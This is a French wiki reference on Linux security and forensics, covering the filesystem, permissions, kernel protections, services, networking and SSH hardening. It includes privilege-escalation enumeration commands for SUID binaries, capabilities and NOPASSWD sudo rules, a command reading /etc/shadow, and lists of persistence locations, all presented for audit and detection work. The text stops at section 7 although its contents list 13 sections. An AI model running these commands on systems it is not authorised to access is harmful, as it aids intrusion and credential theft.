# Wiki Linux — Architecture, Sécurité & Forensics

> Linux est le système d'exploitation dominant des serveurs, du cloud, et des infrastructures critiques. Comprendre son architecture de sécurité est fondamental pour le pentest, l'audit, le hardening, et la réponse à incident.

---

## Table des matières

1. [Architecture Linux : les couches fondamentales](#1-architecture-linux--les-couches-fondamentales)
2. [Système de fichiers : structure et chemins clés](#2-système-de-fichiers--structure-et-chemins-clés)
3. [Permissions et contrôle d'accès](#3-permissions-et-contrôle-daccès)
4. [Mécanismes de sécurité noyau](#4-mécanismes-de-sécurité-noyau)
5. [Gestion des processus et services](#5-gestion-des-processus-et-services)
6. [Réseau : pile, outils et services](#6-réseau--pile-outils-et-services)
7. [Authentification et identité](#7-authentification-et-identité)
8. [Logs et journalisation](#8-logs-et-journalisation)
9. [Forensics Linux : artefacts clés](#9-forensics-linux--artefacts-clés)
10. [Hardening et durcissement](#10-hardening-et-durcissement)
11. [Vecteurs d'attaque et détection](#11-vecteurs-dattaque-et-détection)
12. [Commandes essentielles](#12-commandes-essentielles)
13. [Glossaire](#13-glossaire)

---

## 1. Architecture Linux : les couches fondamentales

### La pile logicielle

```
┌──────────────────────────────────────────────────────────┐
│          Applications (bash, nginx, python, etc.)         │  ← Espace utilisateur
├──────────────────────────────────────────────────────────┤
│          Bibliothèques (glibc, libssl, libpam)            │  ← Libs partagées
├──────────────────────────────────────────────────────────┤
│          Shell (bash, zsh, sh) / Interpréteurs            │  ← Interface utilisateur
├──────────────────────────────────────────────────────────┤
│          System Call Interface (syscalls)                 │  ← Frontière user/kernel
├──────────────────────────────────────────────────────────┤
│     Kernel Linux (scheduler, MM, VFS, networking)         │  ← Espace noyau
│     ├── Gestion mémoire (MM)                              │
│     ├── Scheduler de processus                            │
│     ├── Virtual File System (VFS)                         │
│     ├── Stack réseau (TCP/IP)                             │
│     ├── Drivers matériels                                 │
│     └── Modules kernel (LKM)                             │
├──────────────────────────────────────────────────────────┤
│          Hardware (CPU, RAM, disques, réseau)             │  ← Matériel
└──────────────────────────────────────────────────────────┘
```

### Kernel space vs User space

La séparation kernel/user est la frontière de sécurité fondamentale de Linux.

```
User Space (Ring 3) :
  → Processus avec droits limités
  → Ne peut pas accéder directement au matériel
  → Ne peut pas modifier d'autres processus
  → Communique avec le kernel via les syscalls

Kernel Space (Ring 0) :
  → Accès total au matériel
  → Peut lire/écrire la mémoire de n'importe quel processus
  → Une corruption du kernel = machine compromise

Syscalls (interface entre les deux) :
  → Appels numérotés (ex: read=0, write=1, open=2, execve=59)
  → Validation des paramètres par le kernel
  → Passage contrôlé du mode user au mode kernel
  → Base de seccomp (filtrage des syscalls)
```

```bash
# Voir la version du kernel
uname -r
# Exemple : 6.8.0-45-generic

# Informations complètes
uname -a
# Linux hostname 6.8.0-45-generic #45~22.04.1-Ubuntu SMP x86_64 GNU/Linux

# Distribution
cat /etc/os-release
lsb_release -a           # Si disponible

# Architecture CPU
uname -m
# x86_64 ou aarch64

# Voir les modules kernel chargés
lsmod
# Chercher des modules inhabituels (rootkit possible)
lsmod | grep -v "^Module\|^nf_\|^xt_\|^ip\|^nft\|^veth\|^overlay"
```

### Les distributions Linux et leurs différences de sécurité

```
Famille Debian (Ubuntu, Kali, Debian) :
  → Gestionnaire de paquets : apt / dpkg
  → AppArmor par défaut
  → Logs : /var/log/auth.log, /var/log/syslog
  → Init : systemd

Famille RedHat (RHEL, CentOS, Fedora, Rocky, AlmaLinux) :
  → Gestionnaire de paquets : dnf / yum / rpm
  → SELinux par défaut (MAC obligatoire)
  → Logs : /var/log/secure, /var/log/messages
  → Init : systemd

Famille SUSE (SLES, OpenSUSE) :
  → Gestionnaire de paquets : zypper / rpm
  → AppArmor par défaut
  → YaST pour la configuration système

Alpine Linux :
  → Très léger, utilisé dans Docker
  → musl libc (pas glibc)
  → busybox (utilitaires ultra-compacts)
  → OpenRC comme init (pas systemd)
  → Logs : /var/log/messages

Arch Linux :
  → Rolling release
  → Gestionnaire : pacman
  → Philosophie DIY, sécurité à configurer manuellement
```

---

## 2. Système de fichiers : structure et chemins clés

### FHS (Filesystem Hierarchy Standard)

Le FHS définit l'arborescence standard Linux. Connaître chaque répertoire est essentiel pour l'investigation.

```
/                          → Racine du système
├── /bin   → /usr/bin      → Binaires essentiels (ls, cp, bash, cat)
├── /sbin  → /usr/sbin     → Binaires système (admin root, fdisk, iptables)
├── /lib   → /usr/lib      → Bibliothèques partagées
├── /usr/                  → Unix System Resources (applications)
│   ├── /usr/bin/          → Binaires non-essentiels
│   ├── /usr/local/        → Logiciels compilés localement
│   └── /usr/share/        → Données partagées (docs, man pages)
├── /etc/                  → Fichiers de configuration système
│   ├── /etc/passwd        → Comptes utilisateurs
│   ├── /etc/shadow        → Hashes des mots de passe (root seulement)
│   ├── /etc/group         → Groupes
│   ├── /etc/gshadow       → Hashes des mots de passe groupes
│   ├── /etc/sudoers       → Configuration sudo
│   ├── /etc/ssh/          → Configuration SSH
│   ├── /etc/pam.d/        → Modules d'authentification PAM
│   ├── /etc/cron*/        → Tâches planifiées
│   ├── /etc/hosts         → Résolution DNS locale
│   ├── /etc/resolv.conf   → Serveurs DNS
│   ├── /etc/hosts.allow   → TCP Wrappers (whitelist)
│   └── /etc/hosts.deny    → TCP Wrappers (blacklist)
├── /var/                  → Données variables (logs, databases, caches)
│   ├── /var/log/          → Tous les logs système
│   ├── /var/spool/cron/   → Crontabs des utilisateurs
│   ├── /var/www/          → Racine web par défaut
│   ├── /var/lib/          → Données persistantes des services
│   └── /var/tmp/          → Temporaire persistant entre reboots
├── /tmp/                  → Fichiers temporaires (vidés au boot)
├── /home/                 → Répertoires personnels des utilisateurs
├── /root/                 → Répertoire de root
├── /proc/                 → Pseudo-filesystem : infos kernel en temps réel
│   ├── /proc/[PID]/       → Informations sur chaque processus
│   ├── /proc/net/         → Informations réseau
│   ├── /proc/sys/         → Paramètres kernel (sysctl)
│   └── /proc/modules      → Modules kernel chargés
├── /sys/                  → Pseudo-filesystem : infos matériel/kernel
├── /dev/                  → Fichiers de périphériques
│   ├── /dev/sda           → Premier disque SATA
│   ├── /dev/null          → Poubelle (absorbe tout)
│   ├── /dev/zero          → Génère des zéros
│   ├── /dev/random        → Nombres aléatoires (cryptographique)
│   └── /dev/urandom       → Nombres aléatoires (plus rapide)
├── /boot/                 → Noyau, initramfs, GRUB
├── /opt/                  → Logiciels optionnels tiers
├── /srv/                  → Données des services (web, FTP)
├── /mnt/                  → Points de montage temporaires
└── /media/                → Médias amovibles
```

### Chemins critiques pour la sécurité

```
Comptes et authentification :
  /etc/passwd             → Comptes (lisible par tous, sans mots de passe)
  /etc/shadow             → Hashes mots de passe (root seulement : 640)
  /etc/group              → Groupes
  /etc/sudoers            → Droits sudo (éditer avec visudo)
  /etc/sudoers.d/         → Fichiers sudo supplémentaires
  /etc/ssh/sshd_config    → Configuration du serveur SSH
  ~/.ssh/authorized_keys  → Clés SSH autorisées pour l'utilisateur
  ~/.ssh/known_hosts      → Hôtes SSH connus (empreintes)

Persistance (malware) :
  /etc/cron.d/            → Cron système
  /etc/cron.daily/        → Scripts quotidiens
  /etc/cron.hourly/       → Scripts horaires
  /etc/cron.weekly/       → Scripts hebdomadaires
  /var/spool/cron/        → Crontabs utilisateurs
  /etc/rc.local           → Script au démarrage (si présent)
  /etc/init.d/            → Scripts SysV init
  /etc/systemd/system/    → Units systemd personnalisées
  ~/.bashrc, ~/.profile   → Exécutés au login utilisateur
  /etc/profile            → Exécuté au login tous les utilisateurs
  /etc/profile.d/         → Scripts de profil supplémentaires
  /etc/bash.bashrc        → Bash RC global (Debian)
  /etc/ld.so.preload      → Bibliothèques préchargées (rootkit !)

Logs :
  /var/log/auth.log       → Authentifications (Debian/Ubuntu)
  /var/log/secure         → Authentifications (RedHat/CentOS)
  /var/log/syslog         → Logs généraux (Debian)
  /var/log/messages       → Logs généraux (RedHat)
  /var/log/kern.log       → Logs kernel
  /var/log/audit/audit.log → Logs auditd
  /var/log/wtmp           → Historique connexions (binaire, lu par last)
  /var/log/btmp           → Tentatives de connexion échouées (binaire)
  /var/log/lastlog        → Dernier login par utilisateur

Réseau et configuration :
  /etc/resolv.conf        → DNS
  /etc/hosts              → Résolution locale (check hijacking)
  /etc/hosts.allow        → TCP Wrappers whitelist
  /etc/hosts.deny         → TCP Wrappers blacklist
  /etc/iptables/          → Règles iptables persistantes
  /etc/nftables.conf      → Règles nftables
```

### /proc : la fenêtre sur le kernel

`/proc` est un pseudo-filesystem qui expose les informations du kernel en temps réel. Indispensable pour l'investigation.

```bash
# Informations sur un processus spécifique (PID 1234)
cat /proc/1234/cmdline   # Ligne de commande complète
cat /proc/1234/exe       # Exécutable (lien symbolique)
ls -la /proc/1234/exe    # Chemin réel de l'exécutable
cat /proc/1234/maps      # Zones mémoire mappées
cat /proc/1234/net/tcp   # Connexions TCP du processus
ls /proc/1234/fd/        # Fichiers ouverts (file descriptors)
cat /proc/1234/environ   # Variables d'environnement

# Technique forensique : lire un binaire supprimé en cours d'exécution
# Si malware a été supprimé du disque mais tourne encore
cp /proc/1234/exe /tmp/malware_recovered

# Informations système
cat /proc/cpuinfo        # Processeur
cat /proc/meminfo        # Mémoire
cat /proc/net/tcp        # Toutes les connexions TCP
cat /proc/net/tcp6       # Connexions IPv6
cat /proc/net/arp        # Table ARP
cat /proc/modules        # Modules kernel chargés
cat /proc/mounts         # Systèmes de fichiers montés
cat /proc/sys/net/ipv4/ip_forward  # IP forwarding activé ?
```

---

## 3. Permissions et contrôle d'accès

### DAC (Discretionary Access Control) : le modèle Unix classique

Chaque fichier a un propriétaire (user), un groupe (group), et des permissions pour three parties.

```
Lire les permissions :
  -rwxr-xr--  1  alice  www-data  4096  May 28 14:32  script.sh
  │││││││││    │  │     │         │     │              └── Nom du fichier
  │││││││││    │  │     │         │     └── Date modification
  │││││││││    │  │     │         └── Taille en bytes
  │││││││││    │  │     └── Groupe propriétaire
  │││││││││    │  └── Propriétaire
  │││││││││    └── Nombre de liens
  ││└──┴──┴── Permissions autres (r--)  = lecture seule
  │└──────── Permissions groupe (r-x)  = lecture + exécution
  └───────── Permissions owner (rwx)   = lecture + écriture + exécution
  └ Type : - fichier, d dossier, l lien, b bloc, c caractère, p pipe, s socket
```

```
Valeurs octales des permissions :
  r = 4 (read)
  w = 2 (write)
  x = 1 (execute)

  rwx = 7 (4+2+1)
  rw- = 6 (4+2)
  r-x = 5 (4+1)
  r-- = 4
  --- = 0

  chmod 755 fichier = rwxr-xr-x (owner=7, group=5, others=5)
  chmod 644 fichier = rw-r--r-- (owner=6, group=4, others=4)
  chmod 600 fichier = rw------- (owner=6, group=0, others=0)
  chmod 700 fichier = rwx------ (owner=7, group=0, others=0)
```

```bash
# Modifier les permissions
chmod 755 script.sh
chmod u+x script.sh      # Ajouter exécution au propriétaire
chmod g-w fichier        # Retirer écriture au groupe
chmod o-rwx fichier      # Retirer tous droits aux autres
chmod a+r fichier        # Ajouter lecture à tous (all)

# Changer le propriétaire
chown alice fichier
chown alice:www-data fichier    # user:groupe
chown -R alice:alice /home/alice  # Récursif

# Changer le groupe
chgrp www-data /var/www/html
```

### Bits spéciaux : SUID, SGID, Sticky Bit

Ces bits sont des vecteurs d'attaque majeurs. Ils modifient le comportement d'exécution.

```
SUID (Set User ID) - bit 4 en octal :
  → Le fichier s'exécute avec les droits du PROPRIÉTAIRE, pas de l'exécutant
  → Si root possède un binaire SUID : il s'exécute en root pour tout le monde
  → Représenté par 's' à la place de 'x' pour le owner

  -rwsr-xr-x root root /usr/bin/passwd
       ↑ SUID actif : passwd s'exécute en root pour permettre de changer son propre MDP

SGID (Set Group ID) - bit 2 en octal :
  → Sur un fichier : s'exécute avec les droits du GROUPE du fichier
  → Sur un répertoire : les nouveaux fichiers héritent du groupe du répertoire

Sticky Bit - bit 1 en octal :
  → Sur un répertoire : seul le propriétaire peut supprimer ses fichiers
  → Utilisé sur /tmp pour que les utilisateurs ne suppriment pas les fichiers des autres
  → Représenté par 't' à la place de 'x' pour others

  drwxrwxrwt  root  root  /tmp
                  ↑ Sticky bit
```

```bash
# Trouver les binaires SUID (vecteur PrivEsc majeur)
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# Trouver les binaires SGID
find / -perm -2000 -type f 2>/dev/null

# Trouver les deux
find / -perm /6000 -type f 2>/dev/null

# SUID attendus sur un système propre
ls -la /usr/bin/passwd /usr/bin/sudo /usr/bin/ping /usr/bin/su
# Tout SUID non dans cette liste mérite investigation !

# Ajouter SUID (dangereux !)
chmod u+s /chemin/binaire
chmod 4755 /chemin/binaire

# Retirer SUID
chmod u-s /chemin/binaire
```

### ACLs (Access Control Lists)

Les ACLs étendent le modèle Unix classique pour des permissions plus granulaires.

```bash
# Voir les ACLs d'un fichier
getfacl fichier

# Ajouter une ACL pour un utilisateur
setfacl -m u:alice:rw fichier    # Alice peut lire et écrire
setfacl -m u:bob:r fichier       # Bob peut seulement lire

# Ajouter une ACL pour un groupe
setfacl -m g:www-data:rx /var/www/html

# ACL par défaut sur un répertoire (héritée par les nouveaux fichiers)
setfacl -d -m u:alice:rwx /var/shared/

# Supprimer une ACL
setfacl -x u:alice fichier

# Supprimer toutes les ACLs
setfacl -b fichier
```

### Attributs étendus (chattr / lsattr)

Les attributs étendus du filesystem ajoutent des protections supplémentaires.

```bash
# Voir les attributs
lsattr fichier
lsattr -R /etc/

# Attributs importants
chattr +i fichier       # Immutable : impossible à modifier, déplacer, supprimer (même root)
chattr +a fichier       # Append-only : on ne peut qu'ajouter, jamais modifier (logs)
chattr +s fichier       # Secure delete : rempli de zéros avant suppression
chattr +u fichier       # Undeletable : permet la restauration après suppression

# Retirer un attribut
chattr -i fichier

# Technique d'attaque détection :
# Un rootkit peut mettre +i sur ses fichiers pour empêcher leur suppression
# Chercher des fichiers immutables inattendus :
lsattr /etc/ | grep "^---i"
lsattr /lib/ | grep "^---i"

# Un fichier immutable en /tmp est très suspect
lsattr /tmp/ | grep "^---i"
```

### /etc/ld.so.preload : vecteur de rootkit

```bash
# Ce fichier liste des librairies chargées AVANT toutes les autres
# Un rootkit y insère sa librairie malveillante pour intercepter les syscalls

cat /etc/ld.so.preload
# Un fichier non vide et non justifié = ALERTE ROUGE

# Vérification obligatoire en forensics
ls -la /etc/ld.so.preload
# S'il existe et contient quelque chose d'inhabituel : rootkit probable
```

---

## 4. Mécanismes de sécurité noyau

### Capabilities Linux

Les capabilities fractionnent les droits root en unités indépendantes. Au lieu de donner root entier à un processus, on lui donne seulement les droits dont il a besoin.

```
Capabilities importantes :
  CAP_NET_BIND_SERVICE  → Ouvrir des ports < 1024 (HTTP sur 80 sans root)
  CAP_NET_RAW           → Envoyer des paquets bruts (ping, tcpdump)
  CAP_SYS_ADMIN         → Très large, presque équivalent root (dangereux)
  CAP_SYS_PTRACE        → Attacher un debugger à un autre processus
  CAP_SETUID            → Changer d'UID (potentiel PrivEsc)
  CAP_DAC_OVERRIDE      → Ignorer les permissions DAC (lire/écrire n'importe quoi)
  CAP_DAC_READ_SEARCH   → Ignorer les permissions en lecture uniquement
  CAP_KILL              → Envoyer des signaux à n'importe quel processus
  CAP_SYS_MODULE        → Charger/décharger des modules kernel
  CAP_CHOWN             → Changer le propriétaire de n'importe quel fichier
```

```bash
# Voir les capabilities d'un binaire
getcap /usr/bin/python3
getcap /usr/bin/ping

# Chercher TOUS les binaires avec capabilities (vecteur PrivEsc !)
getcap -r / 2>/dev/null

# Capabilities dangereuses qui permettent PrivEsc
getcap -r / 2>/dev/null | grep -E "cap_setuid|cap_sys_admin|cap_dac_override"

# Voir les capabilities d'un processus
cat /proc/[PID]/status | grep -i cap

# Ajouter une capability
sudo setcap cap_net_bind_service+eip /usr/bin/monapp

# Retirer toutes les capabilities
sudo setcap -r /usr/bin/monapp
```

### Namespaces : isolation des processus

Les namespaces sont la base des conteneurs Docker. Ils isolent différents aspects de l'environnement d'un processus.

```
Types de namespaces :
  PID       → Processus : chaque conteneur a ses propres PIDs (PID 1 isolé)
  NET       → Réseau : interfaces, routes, firewall isolés
  MNT       → Système de fichiers : arborescence isolée
  UTS       → Hostname et domainname isolés
  IPC       → Communication inter-processus isolée
  USER      → UIDs/GIDs : root dans le conteneur ≠ root sur le host
  CGROUP    → Groupes de contrôle isolés
  TIME      → Horloge système isolée (nouveau, Linux 5.6+)
```

```bash
# Voir les namespaces d'un processus
ls -la /proc/[PID]/ns/

# Lister les namespaces actifs
lsns

# Entrer dans le namespace d'un conteneur
nsenter -t [PID] --pid --net --mount /bin/bash

# Voir les namespaces de Docker
ls -la /proc/$(docker inspect --format '{{.State.Pid}}' container_name)/ns/
```

### cgroups : contrôle des ressources

Les **cgroups (Control Groups)** limitent et comptabilisent les ressources (CPU, RAM, I/O) utilisées par les processus.

```bash
# Voir les cgroups du système
ls /sys/fs/cgroup/

# Voir le cgroup d'un processus
cat /proc/[PID]/cgroup

# Voir les limites mémoire d'un cgroup
cat /sys/fs/cgroup/memory/[nom_cgroup]/memory.limit_in_bytes

# Systemd crée des cgroups par service
systemd-cgls             # Arborescence des cgroups
systemd-cgtop            # Utilisation ressources par cgroup
```

### SELinux (Security-Enhanced Linux)

**SELinux** est un système de **MAC (Mandatory Access Control)**. Il ajoute une politique de sécurité obligatoire par-dessus les permissions Unix classiques.

```
Principe :
  Chaque processus et fichier a un contexte SELinux (label)
  La politique définit quels contextes peuvent accéder à quels ressources
  Même root ne peut pas contourner SELinux (sauf si configuré pour)

Modes SELinux :
  Enforcing  → La politique est appliquée, les violations sont bloquées et loguées
  Permissive → La politique est évaluée, les violations sont loguées mais PAS bloquées
  Disabled   → SELinux désactivé (redémarrage requis pour changer)

Contexte SELinux d'un fichier :
  system_u:object_r:httpd_sys_content_t:s0
  │        │        │                   └── Niveau MLS (s0 = défaut)
  │        │        └── Type (le plus important pour les politiques)
  │        └── Rôle
  └── Utilisateur SELinux
```

```bash
# Vérifier le mode SELinux
getenforce
sestatus

# Changer de mode (temporaire)
setenforce 0      # Passer en Permissive
setenforce 1      # Passer en Enforcing

# Mode permanent dans /etc/selinux/config
cat /etc/selinux/config

# Voir le contexte SELinux d'un fichier
ls -Z fichier
ls -laZ /var/www/html/

# Voir le contexte SELinux d'un processus
ps auxZ | grep nginx
ps -eZ | grep httpd

# Restaurer le contexte SELinux par défaut d'un fichier
restorecon fichier
restorecon -R /var/www/html/

# Voir les refus récents
ausearch -m AVC -ts recent
sealert -a /var/log/audit/audit.log | head -50

# Modules SELinux chargés
semodule -l | head -20
```

### AppArmor

**AppArmor** est une alternative à SELinux, plus simple à configurer. Utilisé par défaut sur Debian/Ubuntu.

```
Principe :
  Des profils par application définissent ce qu'elle peut faire
  Accès fichiers, capabilities, connexions réseau autorisés/refusés

Modes par profil :
  enforce   → La politique est appliquée
  complain  → Les violations sont loguées seulement
  disabled  → Profil inactif

Fichiers de configuration :
  /etc/apparmor.d/         → Profils AppArmor
  /etc/apparmor.d/tunables/ → Variables réutilisables dans les profils
  /var/log/kern.log        → Violations AppArmor
  /var/log/syslog          → Violations AppArmor
```

```bash
# Voir l'état de tous les profils
aa-status
apparmor_status

# Profils en mode enforce
aa-status | grep "enforce"

# Voir les violations récentes
dmesg | grep -i apparmor
grep "apparmor" /var/log/kern.log | tail -20
grep "apparmor" /var/log/syslog | tail -20

# Charger un profil
apparmor_parser -r /etc/apparmor.d/usr.bin.firefox

# Désactiver un profil
aa-disable /etc/apparmor.d/usr.bin.firefox

# Passer en mode complain (permissif) pour debug
aa-complain /usr/bin/firefox

# Générer un profil automatiquement
aa-genprof /usr/local/bin/monapp
```

### seccomp : filtrage des syscalls

**seccomp** (Secure Computing mode) filtre les syscalls qu'un processus peut appeler.

```
Modes :
  seccomp strict   → Seuls read, write, exit, sigreturn autorisés
  seccomp-bpf      → Filtre BPF personnalisé (Docker, Chrome, etc.)

Utilisation concrète :
  Docker utilise seccomp pour bloquer ~40 syscalls dangereux par défaut
  Chrome utilise seccomp pour isoler les renderers
  Systemd peut configurer seccomp par service avec SystemCallFilter=

Exemples de syscalls bloqués par Docker (seccomp default profile) :
  keyctl, personality, mount, umount2, ptrace, kexec_load,
  open_by_handle_at, create_module, init_module...
```

```bash
# Voir le profil seccomp d'un processus
grep Seccomp /proc/[PID]/status
# 0 = pas de seccomp
# 1 = mode strict
# 2 = mode filtre BPF

# Voir le profil seccomp d'un conteneur Docker
docker inspect container_name | jq '.[0].HostConfig.SecurityOpt'
```

---

## 5. Gestion des processus et services

### systemd : l'init moderne

**systemd** est le système d'init de la quasi-totalité des distributions Linux modernes. Il remplace SysVinit.

```
Hiérarchie systemd :
  PID 1 = systemd
    ├── Units services (.service)
    ├── Units sockets (.socket)
    ├── Units timers (.timer)   → Remplacement de cron
    ├── Units targets (.target) → Remplacement des runlevels
    ├── Units mounts (.mount)
    └── Units paths (.path)

Emplacements des units :
  /lib/systemd/system/       → Units des paquets installés
  /etc/systemd/system/       → Units personnalisées (priorité sur /lib)
  /run/systemd/system/       → Units temporaires (générées au runtime)
  ~/.config/systemd/user/    → Units utilisateur (sans root)
```

**Anatomie d'un fichier unit service :**

```ini
# /etc/systemd/system/monservice.service
[Unit]
Description=Mon service applicatif
After=network.target          # Démarre après le réseau
Requires=postgresql.service   # Dépendance obligatoire

[Service]
Type=simple
User=www-data                 # S'exécute en tant que www-data (pas root)
Group=www-data
WorkingDirectory=/opt/monapp
ExecStart=/opt/monapp/bin/server --config /etc/monapp/config.yml
ExecReload=/bin/kill -HUP $MAINPID
Restart=on-failure            # Redémarre si crash
RestartSec=5
StandardOutput=journal        # Logs vers journald
StandardError=journal

# Durcissement de sécurité
NoNewPrivileges=yes           # Impossible d'escalader les privilèges
PrivateTmp=yes                # /tmp isolé pour ce service
ReadOnlyPaths=/               # Tout en lecture seule
ReadWritePaths=/var/lib/monapp /var/log/monapp
CapabilityBoundingSet=        # Aucune capability

[Install]
WantedBy=multi-user.target    # Démarrer en mode multi-utilisateur
```

```bash
# Gestion des services
systemctl status nginx
systemctl start nginx
systemctl stop nginx
systemctl restart nginx
systemctl reload nginx        # Recharge la config sans couper les connexions

# Activer / désactiver au démarrage
systemctl enable nginx
systemctl disable nginx

# Voir tous les services et leur état
systemctl list-units --type=service
systemctl list-units --type=service --state=running
systemctl list-units --type=service --state=failed

# Services qui démarrent au boot
systemctl list-unit-files --type=service | grep enabled

# Voir les services non-standard (persistance possible)
systemctl list-unit-files --type=service | grep enabled | grep -v "^lib\|^sys"

# Redémarrer tous les services en échec
systemctl reset-failed

# Voir les dépendances d'un service
systemctl list-dependencies nginx

# Analyser le temps de démarrage
systemd-analyze
systemd-analyze blame | head -20
```

### Cron et timers systemd : tâches planifiées

```bash
# Crontab de l'utilisateur courant
crontab -l
crontab -e     # Éditer

# Crontab d'un autre utilisateur (root requis)
crontab -u alice -l

# Crontabs de tous les utilisateurs (forensics)
for user in $(cut -f1 -d: /etc/passwd); do
  echo "=== $user ==="; crontab -u $user -l 2>/dev/null
done

# Cron système
cat /etc/crontab
ls /etc/cron.d/
ls /etc/cron.daily/
ls /etc/cron.hourly/
ls /etc/cron.weekly/
ls /etc/cron.monthly/

# Crontabs bruts (fichiers)
ls /var/spool/cron/crontabs/

# Format du crontab :
# MIN HEURE JOUR MOIS JOURDESEMAINE COMMANDE
# 0   2     *    *    *             /usr/bin/backup.sh

# Timers systemd (alternative moderne)
systemctl list-timers --all
systemctl list-timers --all | grep -v "^NEXT\|^--"
```

---

## 6. Réseau : pile, outils et services

### Configuration réseau

```bash
# Voir les interfaces réseau
ip addr show
ip a                          # Raccourci
ifconfig -a                   # Ancienne commande (net-tools)

# Voir les routes
ip route show
ip r                          # Raccourci
route -n                      # Ancienne commande

# Voir les connexions actives
ss -tunapw                    # Remplace netstat
# -t TCP, -u UDP, -n numérique, -a toutes, -p processus, -w raw

ss -tlnp                      # Ports TCP en écoute avec processus
ss -tulnp                     # TCP + UDP en écoute
netstat -tulnp                # Ancienne commande

# Voir la table ARP
ip neigh show
arp -a

# Diagnostics
ping -c 4 google.com
traceroute google.com
tracepath google.com          # Pas root requis
mtr google.com                # Traceroute interactif

# DNS
dig google.com
dig google.com MX
dig @8.8.8.8 google.com       # Requête directe au DNS spécifié
host google.com
nslookup google.com

# Capture réseau
tcpdump -i eth0 -nn -w /tmp/capture.pcap
tcpdump -i any port 443 -A
tcpdump -i eth0 src 192.168.1.100
tcpdump -i eth0 "tcp port 80 or tcp port 443"
```

### iptables et nftables : pare-feu Linux

**iptables** est le pare-feu classique Linux. **nftables** est son successeur moderne (depuis Linux 3.13, default sur Debian 10+).

```
Architecture iptables :
  Tables → Chains → Rules

Tables :
  filter  → Filtrage du trafic (défaut) : INPUT, FORWARD, OUTPUT
  nat     → Translation d'adresses : PREROUTING, OUTPUT, POSTROUTING
  mangle  → Modification des paquets
  raw     → Avant le tracking de connexion

Chains par défaut (table filter) :
  INPUT   → Paquets entrants destinés à cette machine
  FORWARD → Paquets qui traversent (routage)
  OUTPUT  → Paquets sortants générés par cette machine
```

```bash
# Voir les règles iptables
sudo iptables -L -n -v                    # Table filter
sudo iptables -L -n -v -t nat             # Table nat
sudo iptables -L -n -v --line-numbers     # Avec numéros de lignes

# Règles basiques
# Autoriser le trafic établi et relié (stateful)
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Autoriser SSH depuis un réseau spécifique
iptables -A INPUT -p tcp --dport 22 -s 192.168.1.0/24 -j ACCEPT

# Bloquer une IP
iptables -A INPUT -s 185.220.101.42 -j DROP

# Bloquer tout le reste en entrée
iptables -P INPUT DROP

# Sauvegarder les règles
iptables-save > /etc/iptables/rules.v4

# nftables (moderne)
nft list ruleset
nft add rule ip filter input tcp dport 22 accept
nft add rule ip filter input drop
```

### Ports et services courants

| Port | Service | Protocole | Risque |
|------|---------|-----------|--------|
| 21 | FTP | TCP | Credentials en clair |
| 22 | SSH | TCP | Brute force, key theft |
| 23 | Telnet | TCP | Tout en clair, abandonner |
| 25 | SMTP | TCP | Relay ouvert, spam |
| 53 | DNS | TCP/UDP | DNS poisoning, exfil DNS |
| 80 | HTTP | TCP | Tout en clair |
| 110 | POP3 | TCP | Email en clair |
| 111 | RPC | TCP/UDP | Enumération services |
| 143 | IMAP | TCP | Email en clair |
| 443 | HTTPS | TCP | Standard sécurisé |
| 445 | SMB | TCP | EternalBlue, ransomware |
| 873 | rsync | TCP | Sync de fichiers non chiffrée |
| 3306 | MySQL | TCP | Exposition base de données |
| 3389 | RDP | TCP | Brute force, BlueKeep |
| 5432 | PostgreSQL | TCP | Exposition base de données |
| 6379 | Redis | TCP | Souvent sans auth, RCE |
| 8080 | HTTP alt | TCP | Panels admin, proxies |
| 27017 | MongoDB | TCP | Souvent sans auth |

```bash
# Scanner les ports ouverts sur la machine locale
ss -tulnp
nmap -sV localhost                        # Avec détection de service

# Trouver quel processus écoute sur un port
lsof -i :80
ss -tlnp | grep :80
fuser 80/tcp                              # PID du processus sur port 80
```

---

## 7. Authentification et identité

### /etc/passwd et /etc/shadow

```bash
# /etc/passwd : lisible par tous, ne contient PAS les mots de passe
cat /etc/passwd
# Format : user:x:UID:GID:commentaire:home:shell
# alice:x:1001:1001:Alice Martin:/home/alice:/bin/bash
# Le 'x' indique que le hash est dans /shadow

# Utilisateurs avec shell interactif (pouvant se connecter)
grep -v "nologin\|false" /etc/passwd | grep -v "^#"

# Utilisateurs UID 0 (root) - ne devrait être qu'un seul
awk -F: '$3 == 0 {print}' /etc/passwd

# /etc/shadow : root seulement (mode 640 ou 000)
# Format : user:hash:dernierchangement:min:max:warn:inactif:expiration:réservé
sudo cat /etc/shadow
# alice:$6$salt$hash...:19510:0:99999:7:::

# Format du hash :
# $1$ → MD5 (cassé, obsolète)
# $2y$ → bcrypt (bon)
# $5$ → SHA-256 (acceptable)
# $6$ → SHA-512 (standard actuel)
# $y$ → yescrypt (très bon, moderne)
# ! ou * → Compte verrouillé (pas de connexion par mot de passe)

# Chercher des comptes sans mot de passe
sudo awk -F: '($2 == "" || $2 == "!!")' /etc/shadow
```

### Sudoers : configuration et risques

```bash
# Voir la configuration sudo
sudo cat /etc/sudoers
sudo ls /etc/sudoers.d/

# Format sudoers :
# user HOST=(runas) COMMANDE
# alice ALL=(ALL:ALL) ALL         → Alice peut tout faire en sudo
# alice ALL=(root) /bin/systemctl → Alice peut seulement lancer systemctl
# alice ALL=(root) NOPASSWD: ALL  → Alice fait sudo SANS mot de passe (DANGER)

# Voir ce que l'utilisateur courant peut faire avec sudo
sudo -l

# Sudo sans mot de passe : vecteur d'escalade majeur
sudo grep -r "NOPASSWD" /etc/sudoers /etc/sudoers.d/ 2>/dev/null

# Sudo avec des binaires exploitables
# gtfobins.github.io liste les binaires qui permettent PrivEsc via sudo
```

### SSH : configuration sécurisée

```bash
# Configuration principale
sudo nano /etc/ssh/sshd_config

# Paramètres de sécurité essentiels :
PermitRootLogin no                  # Jamais se connecter en root direct
PasswordAuthentication no           # Clés SSH uniquement (pas de mots de passe)
PubkeyAuthentication yes            # Clés SSH autorisées
AuthorizedKeysFile .ssh/authorized_keys
MaxAuthTries 3                      # Max 3 tentatives avant coupure
MaxSessions 10                      # Max sessions simultanées
LoginGraceTime 30                   # 30 secondes pour s'authentifier
ClientAliveInterval 300             # Timeout session inactive
ClientAliveCountMax 2
AllowUsers alice bob                # Whitelist d'utilisateurs autorisés
AllowGroups sshusers                # Whitelist de groupes
DenyUsers guest                     # Blacklist
X11Forwarding no                    # Désactiver X11 forwarding
AllowAgentForwarding no             # Désactiver agent forwarding si inutile
Protocol 2                          # SSH v2 seulement (v1 cassé)
Ciphers aes256-ctr,aes192-ctr,aes128-ctr   # Algos sûrs seulement
